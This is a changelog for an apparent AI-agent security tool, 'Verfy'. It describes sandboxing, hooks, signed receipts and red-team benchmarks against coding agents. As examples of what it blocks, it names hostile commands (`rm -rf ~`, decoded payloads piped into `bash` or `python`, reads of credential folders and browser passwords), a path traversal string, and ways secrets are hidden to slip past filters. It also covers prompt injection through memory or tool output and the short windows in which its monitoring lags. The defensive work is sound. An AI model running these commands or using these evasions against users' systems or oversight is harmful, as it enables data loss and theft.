- **Not in this release: hardware-backed signing keys.** Signing with a key in a TPM, the Secure Enclave or a security key was planned here; the TPM on the computer it was built on reported "not ready", and a signing path that was never run against real hardware is not shipped. Time stamps from an independent authority (RFC 3161, `verfy timestamp`) and the transparency log (`verfy log prove`, `verfy log watch`) were already there.

## 0.67.0 (2026-12-14)

macOS holds programs written during a run before they start too, so all three systems now do; scripts written during a
run can be held as well; every agent's calls can be matched to their receipts; and the contained network on Windows
can be deployed to many computers at once.

- **macOS: a program written during the run is refused before it starts.** Under `verfy run --isolate` (or `--native-sandbox --no-exec-new`), Seatbelt is given the programs that were in the project when the run started, by their exact paths, and refuses every other program there before it runs: one the agent compiles, downloads or unpacks during the run cannot start. Linux (the watch, 0.66.0) and Windows (the AppContainer, 0.66.0) already did this, so the three systems now hold it the same way. A project with more than 20,000 programs is not held this way (the profile would be too large) and says so.
- **Scripts written during the run (`--no-run-new`).** With `--watch`, a script written during the run that an interpreter is asked to run (`python new.py`, `node new.js`) is refused before it runs on Linux and stopped within about 50 ms on Windows and macOS (VFY-SCRIPT-006). It is the strictest setting, for code nobody may run unread, and it is off by default: an agent that writes a script and runs it is ordinary work, and Verfy already reads such a script before it runs. Checked on Windows 11: a script written by the command and run with Python was stopped before it could write its file.
- **Every agent's calls matched to their receipts.** The hooks now record a hash of each call's own id (Claude Code's `tool_use_id`, Codex's `call_id`, Gemini CLI's tool call id) in `~/.verfy/call-index.jsonl`, and `verfy completeness` reads Codex and Gemini CLI transcripts too, matching each call by that id. A call made before an agent's hook sent its first id is counted apart (`not_matched`), not reported as unseen.
- **The contained network, for many computers.** `verfy enforce windows network-script` prints the setup as a PowerShell script an administrator deploys with Intune, Group Policy or any tool that runs a script as SYSTEM; the container's identity comes from its name, so the same script works on every computer. Tested as an administrator on a GitHub Windows runner.
- **Open formats.** `docs/spec/server-attestation.md` and `docs/spec/completeness.md` specify the server attestation, the pin file and the completeness result, next to the other formats; verfy.dev/spec lists them all.
- **The installers' changelog is kept in step.** `CHANGELOG.md` in verfy-releases, the first one many people read, had stopped at 0.32.0; it now follows every release, and the release check (`scripts/release_consistency.py`) checks it.

## 0.66.0 (2026-12-14)

A program written while a command runs is refused before it starts, on Linux and Windows.

- **Write or execute, not both.** With `--no-exec-new` (and by default under `verfy run --isolate`), a program whose file was written or changed during the run is refused before it starts: the program an agent compiles, downloads or unpacks and then runs is the code nobody has read. On Linux the watch checks each program start before it runs (seccomp) and refuses one whose file is newer than the run (VFY-SCRIPT-006, with a signed receipt). On Windows the AppContainer gets every right on the project's new files except execute, so Windows refuses to start a program written there, while the programs that were already in the project keep execute. Checked on Windows 11: a program copied into the project during the run was refused (access denied) while one that was there before ran, a Python child process ran, and no grant was left behind; on Linux in CI: a binary copied and made executable during the run was refused (exit 126) and one that was there before ran. A script run by its interpreter (`python new.py`) is read by Verfy's script reader, not refused. `--allow-exec-new` turns it off for builds that run what they build (`cargo test`, `make check`).
- **macOS is not covered before a program starts**: Seatbelt cannot tell a new file from an old one, and checking each program start before it runs needs Apple's Endpoint Security entitlement. There, programs from the temporary folders and Downloads are still refused before they start (0.65.0), and the watch stops others within about 50 ms. `verfy enforce parity` says so.

## 0.65.0 (2026-12-14)

Programs refused before they start on all three systems where a downloaded or written payload lands; an AppContainer
that connects only through Verfy's proxy; one report for every surface; every tool call matched to its receipt, and
a ledger cut short or rewritten named.

- **Refused before it starts, on every system.** Under `verfy run --isolate` (or `--no-exec-temp` with `--landlock` or `--native-sandbox`), no program may be started from the temporary folders or Downloads, where a program an agent fetches or writes to run once lands: Landlock's execute right on Linux, Seatbelt on macOS, and on Windows an AppContainer given every right on its temporary folder but execute. The kernel refuses it before it runs. Checked on Windows 11: a copy of a system program in the container's temporary folder was refused (access denied) while the same program from Windows ran. `--allow-exec-temp` turns it off for tools that need it (`go run`). Every other program is still checked before it runs on Linux and within about 50 ms on macOS and Windows.
- **Windows: an AppContainer whose network goes through Verfy's proxy.** An administrator runs `verfy enforce windows network-setup --yes` once: Windows lets Verfy's network container reach the proxy on this computer (a loopback exemption), and a Windows Firewall rule for that container refuses every other address. `verfy run --appcontainer --proxy` then runs a command in it: each host is checked by the proxy against the policy, and a connection that skips the proxy is refused by Windows. `--isolate` uses it when it is set up. `network-status` says whether it is ready (and whether the firewall is on); `network-remove --yes` takes it out. Tested on a GitHub Windows runner, as an administrator: a direct connection refused, a connection through the proxy made, the cloud metadata address refused.
- **One report for every surface.** `verfy enforce report` reads the receipts and lays out shell, files, network, browser, MCP, subprocesses and dynamic code by the way each reached Verfy (agent hook, MCP gateway, egress proxy, watch), with what was allowed, asked, refused and held, and names the surfaces with no receipts at all.
- **Every tool call matched to its receipt.** `verfy completeness` remakes, from Claude Code's own transcripts, the salted hash each receipt keeps of a call's arguments, and names every call Verfy never saw: the hook was off, removed or skipped. It records the ledger's head each time and checks the heads recorded before are still there as they were, so a ledger cut short or rewritten (which the hash chain alone cannot show) is named too. `--sign` writes the result signed with this computer's key.

## 0.64.0 (2026-12-14)

One enforcement model on Linux, macOS and Windows; the App Control policy from plan to removal; remote MCP servers
pinned by their key and checked again while they run; results of the open corpus anyone can check; release notes and
the site held to the changelog's words.

- **`verfy run --isolate`: the same four limits on every system.** Writes only in the project, the credential folders unreadable, connections only through Verfy's proxy (none on Windows), and every program the command starts checked, each held by that system's own kernel: Landlock (writes, reads and, from Linux 6.7, TCP) with seccomp checking each program before it runs on Linux; Seatbelt (writes, reads, connections only to the proxy) under the watch on macOS; an AppContainer (writes, none of your folders, no network) under the watch on Windows. Checked on Windows 11: a file in the project was read, a connection to the internet was refused by the kernel, and the watch outside saw every program start. `verfy enforce parity` prints what each system holds and where one falls short (macOS and Windows see a program within about 50 ms of its start, Linux before). See `docs/ENFORCEMENT_MODEL.md`.
- **The credential folders, unreadable on Linux and macOS too.** `--hide-secrets` (with `--landlock` or `--native-sandbox`) keeps `~/.ssh`, `~/.aws`, `~/.gnupg`, `~/.kube`, `~/.verfy` and the rest from being read: Landlock grants reading everywhere beside them (it can only grant), Seatbelt refuses them. Windows' sandboxes already closed them.
- **`verfy enforce status`**: every layer of Verfy on this computer in one place, in the order it acts (intercept: agent hooks, the MCP gateway, the browser and screen; decide: the rules; hold: held commands, the OS sandbox, App Control; record: receipts), and whether each is on.
- **The App Control policy, from plan to removal.** `verfy enforce windows plan` writes the policy in audit mode and remembers it; planning again keeps its id and raises its version, as Windows needs for an update. `deploy --yes` puts it in force with Windows' own CiTool, from an administrator's terminal only, and refuses a refusing policy that never ran in audit mode here. `status` says whether it is in force (readable without an administrator), `events` what it refused or would have, `promote` writes the refusing version after audit mode, and `remove --yes` takes it out. Verfy runs none of these by itself.
- **Remote MCP servers pinned by their key, and checked again.** `verfy attest server --url` now pins the server's public key (the certificate's SubjectPublicKeyInfo), so a renewed certificate for the same key still matches and one for another key does not, and records the TLS version. Under `verfy proxy --attest`, a pinned remote server is checked again every ten minutes while the gateway runs; when its key stops matching, the gateway stops.
- **Corpus results anyone can check.** `verfy bench corpus FILE --sign OUT` writes the result signed with this computer's key, with the corpus file's SHA-256, so a researcher can publish what they found and anyone can check it with `--check-result OUT` (and the file). Every corpus in the repository now runs in the nightly red team on all three systems, and a form for sending public techniques as corpus lines is on GitHub (a new bypass is still reported privately).
- **Release notes and the site say the changelog's words.** The release check (`scripts/release_consistency.py`) now also checks that the GitHub release notes and verfy.dev's changelog carry this version's section of CHANGELOG.md, not only its number.

## 0.63.0 (2026-12-14)

Windows holds files and the network in the kernel without an administrator, and can refuse programs before they
start with a policy the person deploys; MCP servers are attested; the browser's own pages, system prompts and the
browser's state are checked; programs an agent compiles are held like hidden code; and an open format for anyone's
attacks.

- **Windows: an AppContainer, held by the kernel, no administrator needed.** `verfy run --appcontainer -- CMD` runs a command in an AppContainer, the sandbox Windows gives Store apps and browser renderers. Windows checks everything it opens against the container's own identity: it may write only in the project (and `--allow-write` paths), read none of your own folders (your home, `.ssh`, other projects, browser profiles), and connect nowhere, not even to this computer: Windows' filtering platform refuses each connection before a packet leaves (`--allow-net` gives it the network). Everything it starts stays in the container, in a job. Verfy grants the container access for the run and takes it back after; a journal puts it back if a run is killed. Checked on Windows 11: a read of a file outside the project, a write outside it and connections to the internet and to this computer were all refused by the kernel, a write inside worked, and no grant was left behind.
- **Held commands on Windows use it.** With `"scripts": {"contain": "on"}`, a command Verfy cannot read first now runs in an AppContainer on Windows, under the watch: no network and none of your folders, instead of low integrity with connections that were only routed through the proxy. `"contain_network": "proxy"` keeps the 0.62.0 behaviour; an MCP server under `verfy proxy --contain` still runs that way, since a server needs the network.
- **Windows: refuse programs before they start.** `verfy enforce windows` writes an App Control for Business (WDAC) policy that allows everything else and denies programs agents misuse (mshta, wscript, cscript, wmic, bitsadmin, installutil, regasm, regsvcs, cmstp, msxsl, odbcconf, or `--deny` your own), matched by the name Windows reads from the program itself, so a renamed copy is refused too; `--deny-path` adds folders no program may start from. The kernel enforces it for every process, whoever starts it. It is written in audit mode first (Windows logs what it would refuse; `--events` lists it), `--enforce` writes the refusing one, and the binary policy is made with Windows' own `ConvertFrom-CIPolicy`, which checks it. Verfy never deploys it: an administrator runs `CiTool --update-policy`, and `CiTool --remove-policy` takes it out.
- **MCP server attestation.** `verfy attest server NAME -- CMD` hashes what a server runs (the program, the script it is given, the package and version a launcher fetches, the container image and its digest; for a remote server its URL and certificate) and signs it with this computer's key (`verfy.server-attestation/1`), saying which parts are not pinned (a package with no exact version, an image with no digest). `--pin` writes it to `verfy.attest.json`; `verfy proxy --attest` then refuses to start a server that is not what was pinned, before it runs, and signs what it started. `verfy attest verify` checks a statement. verfy.lock pins what a server says; this pins what it is.
- **The browser's own pages.** Sending a browser to its saved passwords, passkeys, cards or addresses (`chrome://settings/passwords`, `chrome://password-manager`, `edge://wallet`, `about:logins` and the like) is refused; other pages of the browser itself (extensions, flags, settings) ask (VFY-WEB-006). A `javascript:` URL is read as page code, and a page made from a `data:` URL asks.
- **What a click lands on.** When the hook can tell which window has focus, a click or keystroke on a system prompt that asks a person for permission or a password (Windows UAC and credentials, macOS authorization and Touch ID, polkit, pinentry, ssh-askpass) is refused: only the person answers it. Acting on, or a screenshot of, a password manager asks, and so does a click in the system's settings (VFY-WEB-007).
- **The browser's state.** Tools that read the browser's cookies or stored data, change them, add headers to every request or route its requests ask (VFY-WEB-008).
- **Programs an agent compiles.** `gcc x.c -o x && ./x`, `go build -o bin/app && ./bin/app` and the like ask (a program written by the same command it runs in), and running a compiled program the agent built or changed in this session asks (VFY-SCRIPT-006): machine code cannot be read before it runs. With `contain` on, both run in the sandbox instead.
- **An open format for anyone's attacks.** `verfy bench corpus FILE` runs attacks and harmless calls written as JSON lines in `verfy-corpus/1` (`docs/BYPASS_CORPUS.md`), so a researcher, a customer or another vendor can test Verfy, or any other guard, with the same file. `verfy bench corpus --export FILE` writes Verfy's own surface red team in that format. `docs/PENTEST_SCOPE.md` is the scope, rules and safe harbor for an outside penetration test.
- **`verfy bench surfaces`** has a browser group: 604 attacks and 37 harmless inputs, 0 got through, 0 false alarms; both engines agree on every case.

## 0.62.0 (2026-12-12)

Holding instead of asking: MCP servers and commands that cannot be read first run inside this system's sandbox; the
window that has focus, remote servers and page code are checked more closely; and a red team for all of it on three
systems.

- **MCP servers in the sandbox.** `verfy proxy --contain` (and `verfy setup --contain-servers --write` for every local server) runs a server inside this system's sandbox with every program it starts checked. Linux: Landlock keeps its writes to the project and, from Linux 6.7, its connections to Verfy's proxy, under the watch. macOS: Seatbelt keeps writes to the project and lets it connect only to the proxy. Windows: low integrity in a job keeps writes to the project, its connections go through the proxy, and the watch outside follows everything inside (checked on Windows: a server's helper that reached for the cloud metadata address was stopped in 0.1 s, and its write outside the project refused). A Playwright MCP server's browser goes through the proxy too (`PLAYWRIGHT_MCP_PROXY_SERVER`).
- **macOS: connections only through the proxy.** `verfy run --native-sandbox --proxy` on macOS has the kernel refuse any connection that does not go to Verfy's proxy, which checks each host against the policy before the connection is made (checked on a Mac in CI).
- **Commands that cannot be read are held, not asked about** (opt in: `"scripts": {"contain": "on"}` in your own policy). When every finding is one of the asks for code Verfy cannot read first (code decoded or downloaded and run, machine code, a script piped into a shell, inline code it cannot follow, a program from a temporary folder), Claude Code runs the command inside the sandbox instead (`updatedInput`), and the receipt says `"sandbox": "verfy-contain"`. Anything blocked stays blocked, anything else still asks, and a project's policy cannot turn it on. On Windows only a plain command (no shell syntax) can be held, since Git Bash cannot start at low integrity; the rest still asks.
- **The window that has focus.** For a computer-use call the hook asks the system which program has focus (Windows: the foreground window; macOS: the frontmost application, no permission needed; Linux with X11: `xdotool`). Text typed into a terminal is checked as a command even without Enter (VFY-WEB-005). It only adds findings; `VERFY_FOCUS=off` turns it off.
- **Remote MCP servers.** What is handed to a remote server (`verfy bridge --url`) leaves this computer, so a key in its arguments is refused and personal data asks, as for any other send.
- **Page code, harder to hide.** Bracket access (`document['cookie']`), aliases (`const f = fetch`), every way a page sends (images, beacons, sockets, `location`, `postMessage`), and names built while the code runs (`d['coo' + 'kie']`, `Reflect.get`, `atob`) or modules loaded from the network now count (VFY-WEB-004).
- **The watch on Windows and macOS no longer loses a program whose parent it stops.** A refused program is frozen first (suspended), what it started is read again and stopped with it, youngest first; and on Windows a program whose parent ended is still followed. Found by the release's own end-to-end run on Windows: a venv's `python.exe` is a launcher, and the `ping` the real interpreter had just started kept running after the interpreter was stopped.
- **`verfy bench surfaces`**, a new red team: 488 attacks on page code, the screen, remote servers and hidden code, built from parts, and 29 harmless inputs of the same shapes: 0 got through, 0 false alarms; the browser engine gives the same answer on every one. **Every red team now runs on Linux, macOS and Windows** nightly and on each release tag (`.github/workflows/adversarial.yml`). They are written by the people who write the rules, so they are not an independent test; `docs/ADVERSARIAL_TESTING.md` says how outside testers can try and report.

## 0.61.0 (2026-12-11)

What an agent does on the screen and inside web pages, what an MCP server starts, and code that is hidden until it runs.

- **Computer use is checked.** A computer-use tool (Claude's `computer`, Claude in Chrome, `type_text_at` and the like) acts by coordinates and keystrokes. Text it types is treated as leaving the computer: a key or token is refused (VFY-SEC-001), personal data asks. Text typed and followed by Enter is checked as the command it would be in a terminal or a Run box (VFY-WEB-005): `rm -rf ~` and Enter is refused. Clicks by coordinates have no name to check and are recorded.
- **Code an agent runs inside a web page is read** (`javascript_tool`, Playwright's `browser_evaluate` and others, VFY-WEB-004): page code that reads cookies, stored tokens or a password field and sends data out is refused; reading them alone asks, since the agent would see them; code that builds and runs more code asks; every host written in the code is checked against the policy (cloud metadata, deny lists). A form field given a card number asks (VFY-DLP-001).
- **What an MCP server starts is watched.** `verfy proxy --watch` runs a local server under `verfy run --watch`, so every program the server starts while it runs is checked against the policy, at any depth: before it runs on Linux, stopped within about 50 ms on Windows and macOS (checked: a PowerShell a server's helper started, reaching the cloud metadata address, stopped in 0.1 s). Receipts name the server (`mcp:NAME`). `verfy setup --watch-servers --write` puts every local server of every agent under the watch, and adds it to servers already behind the gateway; `verfy setup --undo` takes it out with the rest.
- **Code hidden until it runs is read.** When a script runs code it decodes (`exec(base64.b64decode(...))`, `eval(Buffer.from(..., 'hex'))`, zlib or gzip in base64) and that code is written in the file, Verfy decodes it and checks it with the same rules (VFY-SCRIPT-001, "code hidden as base64"): a hidden `rm -rf ~` is refused instead of only asked about. A script that loads or runs machine code while it runs (ctypes, cffi, FFI, WebAssembly, a module loaded from a path) asks (VFY-SCRIPT-004). A command that decodes text and pipes it straight into an interpreter (`base64 -d | python`, `xxd -r | bash`) is refused (VFY-SH-041).
- Test coverage report lists the least covered modules first, and more tests: see BENCHMARK.md for the figure.

## 0.60.0 (2026-12-11)

What a program started later does is watched for every agent, and the sandbox needs nothing installed first.

- **`verfy launch AGENT`**: starts any coding agent (Codex, Gemini CLI, Cursor's agent, Copilot CLI, Claude Code or any other command) under Verfy's watch, so every program the agent or anything it started runs is checked against the policy, not only the tool calls its hook sends. On Linux each start waits for the policy (seccomp); on Windows and macOS a refused program is stopped within about 50 ms of starting (checked: a PowerShell an agent started, reaching the cloud metadata address, stopped in 0.1 s). The agent's hook goes on checking each tool call.
- **`verfy setup --write` says how to watch what comes later**: `verfy shell-watch on` for Claude Code (`verfy start` already offers it), `verfy launch` for the other agents.
- **`verfy run --sandbox` without Anthropic's `srt`**: when `srt` is not installed, the system's own sandbox runs the command instead of nothing (Landlock and seccomp on Linux, Seatbelt on macOS, low integrity in a job on Windows), and says so: writes are kept to the project before they happen, and on Linux Verfy's proxy keeps its connections to the hosts the policy allows. `srt` adds limits on reading (and on hosts on macOS and Windows); `verfy sandbox install` installs it with npm after asking. `--srt-only` keeps the old behaviour: no `srt`, no run. A command that ran under `srt` before still does.
- **Verfy Cloud: a key used in two places.** An upload signed by a device's own key that does not follow its chain (the same sequence number with other content, or a link to another head) was refused before; now the team is told (notification event `chain.fork`) and the audit log keeps it, with advice to revoke the device and rotate its key.
- **Test coverage measured**: a CI job runs every test under coverage.py: 80% of lines and branches of the package (23,833 statements, 9,598 branches).
- Dependencies: cryptography 51.0.1 (the lock files compiled again for Python 3.10 and 3.13), CodeQL 4.39.5, scorecard-action 2.6.0, trufflehog 3.100.1.

## 0.59.0 (2026-12-08)

Calls that went around Verfy found for Codex CLI and Gemini CLI too, and decision time measured under load on every system.

- **`verfy coverage` reads Codex CLI and Gemini CLI sessions**, not only Claude Code's: Codex's rollout files (`~/.codex/sessions/…/rollout-*.jsonl`: function, shell, custom-tool calls and web searches) and Gemini's chat records (`~/.gemini/tmp/*/chats/session-*.jsonl`, and the older `.json`). Each session's calls are compared with the receipts of the same session, or, when the agent names sessions another way, with that agent's receipts in the session's time. A session with calls and no receipts means its hook was off or removed; one with fewer receipts than calls had calls the hook does not see (a Codex web search, for example). `--agent claude|codex|gemini|all`.
- **`verfy bench speed` measures more**: 100 agents deciding at once in one process, the engine's memory, and the hook's cold start against Python's own. On the Windows machine 0.59.0 was built on: 100 agents at once P95 1.4 ms, P99 2.3 ms, about 2,400 decisions a second; one decision P95 1.9 ms; a Recorder call with its receipt P95 6.0 ms; the hook as its own process P50 132 ms, of which Python's start is 38 ms; the engine takes about 2.3 MiB.
- **A Speed workflow** runs the same on Linux, macOS and Windows for each release tag and keeps the numbers; verfy.dev's speed figures now come from it (they were 0.28.1's, from one laptop).

## 0.58.0 (2026-12-08)

Keys that can be rotated without breaking the evidence, both kinds of DLP error measured, one meaning for each decision on every surface, and adapters for Google ADK and PydanticAI.

- **`verfy key rotate`.** A new signing key with an unbroken line from the old one: a `verfy.keyrotation/1` statement signed by both keys names the old ledger's head; the old ledger is closed and kept, with the old public key, and still verifies with it; the new ledger's first receipt names the statement; the old secret is deleted. `verfy key verify-rotation` checks the three ties, so a receipt signed with a copy of the old key after the hand-over is found. Verifiers need nothing new. A machine enrolled in Verfy Cloud asks for `--force` (enroll it again after).
- **`verfy bench dlp` measures false alarms too**: 400 harmless texts (commit messages, logs, invoices, tracking numbers, hashes, UUIDs, dates, base64 of ordinary text, one support address and phone line) sent the same four ways as the secrets: 0 false alarms in 1600 sends, alongside 0 of 684 secrets and personal data missed. CI fails on either.
- **One meaning for each decision.** docs/spec/decisions.md says what `allow`, `ask`, `deny`, `modify` and `defer` mean and how each agent, the gateway, the ACS Guardian and the Recorder are told; the rule is that a decision is never weakened on the way (an `ask` where nobody can be asked is a `deny` that says why). Tests check it for every hooked agent.
- **Google Agent Development Kit** (`VerfyAdkPlugin`, or `verfy_callbacks` on one agent) and **PydanticAI** (`VerfyToolset` around any toolset). Both pass the nine-check conformance kit, in CI through a real run of `google-adk` 2.16.0 and `pydantic-ai` 2.79.0 with a scripted model.

## 0.57.0 (2026-12-08)

The operating system refuses program starts on macOS and Windows too, and the coverage table is checked against the code.

- **macOS: `verfy run --native-sandbox --exec-allow PROGRAM`.** Seatbelt's `process-exec` rule: the kernel refuses to start any program but the command and the ones named, before it runs, at any depth. Until now macOS could only see a program after it started (`--watch`, every 50 ms). Checked on a real Mac in CI: the command runs, a program it does not name does not start.
- **Windows: `verfy run --native-sandbox --max-processes N`.** The job object's active-process limit: Windows refuses to create a process beyond N, so `--max-processes 1` lets the command run and start nothing; checked on Windows in CI and by hand (`WinError 1816` for the refused start). It limits how many programs, not which: Windows has no per-program rule without an administrator (AppLocker, WDAC) or a signed driver. `--container --max-processes N` sets the container's process limit.
- **The coverage table is tested against the code.** For each coding agent's hook, every cell the table marks as stopped before it happens (shell, files, network, MCP) is checked with that agent's own hook payload: 19 cells, each refused or asked about. A runtime that only watches may never be marked as preventing.
- The security model and the coverage table say what changed: macOS and Windows runtimes now prevent program starts with these flags.

## 0.56.0 (2026-12-08)

Personal data however it is hidden, a conformance kit every framework adapter passes, containers and Kubernetes, and a written threat model.

- **Personal data, hidden.** `verfy bench dlp` now also sends cards, IBANs, social security numbers, passport MRZ lines and lists of e-mail addresses and phone numbers out, hidden the fourteen ways secrets are. **Its first run found 271 of 684 not caught (39.6%):** the personal-data rules read only the plain text. They now also read every hidden form (base64, hex, rot13, reversed, spaced, JSON escapes, character codes, short encoded runs, odd dashes, a number cut over two arguments), each form with the checks it can carry without false alarms: a number read backwards is not checked as a card, a squashed list is counted on its own. 0 of 684 now, besides 4 left on purpose and printed with why (a card number written backwards: checking every number backwards would flag order numbers). Both engines; ten new shared fixtures, harmless text among them; the benchmark's numbers did not change.
- **The adapter conformance kit** (`verfy adapter check MODULE:FUNCTION`, `verfy.integrations.conformance`): nine checks, run through a real tool call in the adapter's framework, that the call is refused before the tool runs, fails closed, leaves the right receipts, marks the session after instructions and keeps parallel calls apart. CI runs it through LangGraph, LlamaIndex, AutoGen and Semantic Kernel, and through the reference adapter on every machine.
- **`verfy run --container IMAGE`**: the command in a throwaway Docker or Podman container with no network, a read-only root, no capabilities, `no-new-privileges`, a process limit and the project at `/work` the only place it writes; checked in CI on Linux with a real container.
- **`verfy k8s egress --agent NAME`**: an agent pod's egress rules from the policy: a NetworkPolicy that allows DNS only, and a CiliumNetworkPolicy that allows the hosts in `network.allow` by name.
- **`Recorder(budget="cloud", offline_grace=SECONDS)`**: when Verfy Cloud cannot be reached, its last "still in force" stands for that long, then everything under the mandate stops. The default stays 0: fail closed at once.
- **docs/SECURITY_MODEL.md**: what is protected, who attacks, and the boundary of each layer and runtime, with what each prevents and what it only detects.

## 0.55.0 (2026-12-08)

The runtime guardian: every OWASP ACS hook judged and chained, data that may not leave the computer, capabilities a hand-over cannot widen, and the release checked everywhere it is published.

- **`verfy acs serve` judges all 19 ACS hooks**, not only tool calls. Memory and retrieval poisoning: a memory write holding text written as instructions, or a secret, is refused, and a session that read instructions may not write memory that outlives it; retrieved documents, recalled memories and tool outputs written as instructions are removed (MODIFY) and mark the session, so risky actions after need a person. Secrets in what the person types or the agent answers are masked. A skill whose body or digest changed since it was registered is refused. A subagent starts under its parent's marks, and nothing starts while `verfy stop` is on. Every step is a ContextEntry in the session's hash chain (ACS §8.2, with `request_hash`), the head in every answer; a request naming another head is refused. DEFER (`--ask-as defer`) and MODIFY are supported, `--no-modify` for clients that cannot apply one, and wrapped `protocols/MCP/tools/call`. Verfy accepts the `acs-core` and `acs-audit` profiles a client asks for; ACS has no official conformance suite yet, so docs/ACS.md lists each requirement and the test that checks it.
- **Data lineage (VFY-FLOW-001).** When an agent reads something sensitive (a file the policy calls sensitive, a result holding a secret, or data a program marks with `Recorder.mark_sensitive`), Verfy keeps salted fingerprints of it, not the text: its value-like words and winnowed 40-character pieces. A later action in the same session that sends any of it out (a network call, a message, a payment, a shell command that reaches the network), also base64, hex or reversed, is refused, naming where the data came from. Writing it into the project is not refused. Claude Code (PostToolUse), the ACS Guardian and the Recorder.
- **Capabilities.** A hand-over or mandate can carry scopes, `CAPABILITY:RESOURCE` such as `fs.read:/srv/app/**`, `http:https://api.github.com/**` or `payments.send:*` (`verfy mandate issue --scope`, `Recorder.delegate(scopes=...)`); anything outside them is refused (VFY-DLG-005). Paths are normalised first, so `/srv/app/../etc/passwd` is not under `/srv/app`. A hand-over made under another keeps only the scopes its parent covers, and `verify_chain` refuses one that widens them, or a mandate's merchants.
- **Agent identity.** A passport can name the agent that starts this one (`--parent`, a did:key), the scopes it holds, and runtime facts: system, Python, Verfy and the SHA-256 of the agent's code (`--code`), marked as reported by the issuer, not a hardware attestation.
- **`verfy bench speed`**: P50, P95 and P99 of a decision on this computer. On the Windows machine 0.55.0 was built on: in-process decision P95 1.9 ms (target 5), a Recorder call with its receipt P95 8.8 ms (target 15), the hook as its own process P95 184 ms, of which Python's own start is about 50 ms. The 272 ms on the site was 0.28.1's.
- **Releases are checked where they land.** `scripts/release_consistency.py` compares PyPI, the GitHub release, the installers and builds, the Action's `v1` tag, and verfy.dev's home page and changelog; CI runs it daily, and the release script at the end of each release. Each release now carries a CycloneDX 1.6 SBOM (`verfy-X.Y.Z.cdx.json`, signed with Sigstore and in SHA256SUMS).
- **Dependencies.** The Rust verifier no longer uses the `rsa` crate (RUSTSEC-2023-0071 is about private-key operations; the verifier only checks signatures): RSASSA-PKCS1-v1_5 verification is written out with `num-bigint` and checked against the shared vectors. The sandbox workflow's lock pins zod 4.6.7 and node-forge 1.4.4.

## 0.54.0 (2026-12-07)

One budget for many agents on many machines, counted once per payment; a public table of what Verfy sees and stops; a red team for identity and authority, and the hole it found.

- **The mandate ledger.** A task mandate can name the merchants its agent may pay (`verfy mandate issue … --merchant Hetzner --merchant "Acme Cloud"`) and its currency is now held to: a payment to anyone else, or in another currency, is refused on the machine (VFY-DLG-004) and in Verfy Cloud. Every payment under a mandate whose budget Verfy Cloud holds is one row with an idempotency key: sent again after a lost answer, or with the same `idempotency_key` argument, it is counted once and answered as the first time; the same key for a different payment is refused. Payments from every machine of the organization are counted one after another, so a hundred agents cannot together pass one budget. `verfy mandate payments ID` lists every payment, allowed or refused, to reconcile with the payment provider.
- **`verfy coverage --matrix`**, also at verfy.dev/coverage: for each agent (Claude Code, Codex, Gemini CLI, Cursor, Copilot, Devin, any MCP client through the gateway), framework (LangGraph, LlamaIndex, CrewAI, OpenAI Agents SDK, AutoGen, Semantic Kernel, Microsoft Agent Framework, any Python agent) and runtime (`verfy run --watch`, `--native-sandbox`, `--proxy` on each system), whether shell, files, network, browser, MCP, programs started, payments, hand-overs and agent messages are stopped before they happen, stopped after they start, only recorded, or not seen, and how. Made from what the hooks and integrations do, and tested; what only watching gives is never called prevention.
- **`verfy bench trust`: a red team for identity and authority.** 31 attacks run through the code agents use: forged, replayed, redirected, changed or expired messages between agents; hand-overs that widen their tools, outlast their parent, are signed by the wrong key or were withdrawn; payments over a budget, to another merchant, in another currency, under a withdrawn mandate, outside its tools; changed or withdrawn passports. **Its first run found one real hole: a negative payment under a Recorder rule or mandate lowered the running total, so -500 followed by 550 went through a budget of 100.** A negative amount is now refused by every amount rule. 31 of 31 refused; CI fails on any.
- **The Open Trust Protocol.** The formats page now says which format answers which question between companies (who the agent is, what it may do, whether a message is its own, what it did, whether a third party can check it), with two new pages: `verfy.a2a/1` and the mandate ledger with revocation.
- Line endings: three files 0.53.0 wrote with Windows line endings are back to LF.

## 0.53.0 (2026-12-07)

A red team for secrets and what it found, signed messages between agents, the operating system refusing writes on macOS, and revocations every machine sees.

- **`verfy bench dlp`: a red team for secrets.** Six kinds of secret (an AWS key, a GitHub token, an OpenAI key, a Stripe live key, a Slack token, a private key; made up, of the right shape) sent out four ways (a `curl` body, a query string, an MCP message, an e-mail), each hidden fourteen ways. **The first run found 208 of 342 not caught as a secret (60.8%)**: base64 inside base64, the text reversed, rot13, spaces, dashes or newlines between the characters (also as `\n` or `%0A`), JSON `\u` escapes, lists of character codes, gzip in base64. Fixed in both engines: the rules now read each of those forms too, and compressed data going out asks, since what it holds cannot be read. Now 0 of 342; CI runs it and fails on any. The benchmark's numbers did not change.
- **Signed messages between agents (`verfy.a2a/1`).** `Recorder.send_to(agent, body)` signs a message with the agent's own key, for one receiving key, until a set time (at most an hour), with a nonce and the hand-over the sender works under. `Recorder.receive(msg, accept=[...])` refuses one from a sender not accepted, addressed to another agent, changed, ended, or seen before; when the body holds text written as instructions, the session is marked and risky actions after it need a person (VFY-SESSION-002). Both sides are receipts.
- **`verfy run --native-sandbox` on macOS.** The command runs under Seatbelt (`sandbox-exec`, no administrator): the kernel refuses any write outside the project and the temporary folders before it happens, for the command and everything it starts. Checked on a real Mac in CI: a write in the project works, one in the home folder fails and nothing is written.
- **Revocations every machine sees.** `verfy mandate revoke` sends the owner's signed list to Verfy Cloud when the machine is enrolled; a `Recorder(budget="cloud")` on any machine of the organization asks before each action (at most every 15 seconds) and stops under a withdrawn mandate (VFY-DLG-002), and a payment under one is refused in Verfy Cloud too. `verfy passport revoke` publishes the issuer's signed list, which anyone reads at `/api/v1/passports/revocations/{did}`; `verfy passport verify --online` checks against it, and Verfy Exchange marks a withdrawn passport.

## 0.52.0 (2026-12-07)

What an allowed command starts later, seen on every system; and a one-minute start in plain words.

- **`verfy run --watch` on Windows and macOS.** Until now only Linux could follow the programs a command starts (seccomp, checked before each one runs); elsewhere `--watch` was refused. Now Windows and macOS read the command's process tree every 50 ms: each new program, at any depth, is checked with the same rules and recorded as a receipt, and one the policy refuses is killed with everything it started. Windows reads the process list and each command line through the Windows API (no administrator needed), macOS through `ps`. It is seen and stopped, not prevented: a program can run for up to about 50 ms first, which `SECURITY_LIMITATIONS.md` says plainly. Tested here on Windows: a refused program that would have run for five seconds was stopped after 0.19 s.
